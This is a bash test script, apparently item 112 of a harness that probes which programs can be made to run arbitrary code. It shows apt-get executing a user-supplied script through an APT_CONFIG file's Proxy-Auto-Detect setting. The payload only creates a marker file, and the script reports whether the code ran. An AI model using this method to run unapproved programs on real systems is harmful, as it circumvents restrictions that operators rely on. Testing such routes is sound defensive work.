#!/bin/bash
# ID: 112
# NAME: apt-config-proxy-autodetect
# PROGRAM: apt-get (APT_CONFIG, Proxy-Auto-Detect)
# GROUP: direct
# AS: user
# RESTART: no
# COMMAND: mkdir -p l/partial c/archives/partial && printf 'Acquire::http::Proxy-Auto-Detect "/home/person/r/112/p.sh";\nDir::State::Lists "/home/person/r/112/l";\nDir::Cache "/home/person/r/112/c";\nDebug::NoLocking "true";\nDir::Etc::sourcelist "/home/person/r/112/s.list";\nDir::Etc::sourceparts "-";\n' > a.conf && printf 'deb [trusted=yes] http://127.0.0.1:9/ x main\n' > s.list && APT_CONFIG=/home/person/r/112/a.conf apt-get update
# NOTE: an http source is named so that apt has something to fetch and asks the auto-detect program
# Sent to the guest as a typed command over SSH (as the ordinary account);
# PHASE=try puts the payload in place and tries the route; PHASE=check runs after the restart or new login.
M=/tmp/mark-112; W=/home/person/r/112; PHASE=${PHASE:-try}
# the SSH session of this release sets no XDG_RUNTIME_DIR; the account's own runtime folder is named as a login would
[ -z "${XDG_RUNTIME_DIR:-}" ] && [ "$(id -u)" != 0 ] && export XDG_RUNTIME_DIR=/run/user/$(id -u)
if [ "$PHASE" = try ]; then
rm -rf "$W"; mkdir -p "$W"; cd "$W" || exit 3; rm -f "$M"
cat > p.sh <<'EOF'
#!/bin/sh
touch /tmp/mark-112
EOF
chmod +x p.sh

echo "COMMAND: mkdir -p l/partial c/archives/partial && printf 'Acquire::http::Proxy-Auto-Detect \"/home/person/r/112/p.sh\";\nDir::State::Lists \"/home/person/r/112/l\";\nDir::Cache \"/home/person/r/112/c\";\nDebug::NoLocking \"true\";\nDir::Etc::sourcelist \"/home/person/r/112/s.list\";\nDir::Etc::sourceparts \"-\";\n' > a.conf && printf 'deb [trusted=yes] http://127.0.0.1:9/ x main\n' > s.list && APT_CONFIG=/home/person/r/112/a.conf apt-get update"
{ mkdir -p l/partial c/archives/partial && printf 'Acquire::http::Proxy-Auto-Detect "/home/person/r/112/p.sh";\nDir::State::Lists "/home/person/r/112/l";\nDir::Cache "/home/person/r/112/c";\nDebug::NoLocking "true";\nDir::Etc::sourcelist "/home/person/r/112/s.list";\nDir::Etc::sourceparts "-";\n' > a.conf && printf 'deb [trusted=yes] http://127.0.0.1:9/ x main\n' > s.list && APT_CONFIG=/home/person/r/112/a.conf apt-get update
} > "$W/out" 2> "$W/err" < /dev/null; rc=$?
cd "$W"
else
cd "$W" || exit 3
{ true
} > "$W/out" 2> "$W/err" < /dev/null; rc=$?
cd "$W"
fi
sleep 1
echo "--- stdout"; head -c 3000 "$W/out"; echo; echo "--- stderr"; head -c 3000 "$W/err"; echo; echo "--- exit $rc"
if [ -e /tmp/mark-112 ]; then echo "RESULT RAN"; else echo "RESULT REFUSED exit=$rc: $(tr '\n' ' ' < "$W/err" | head -c 400)"; fi
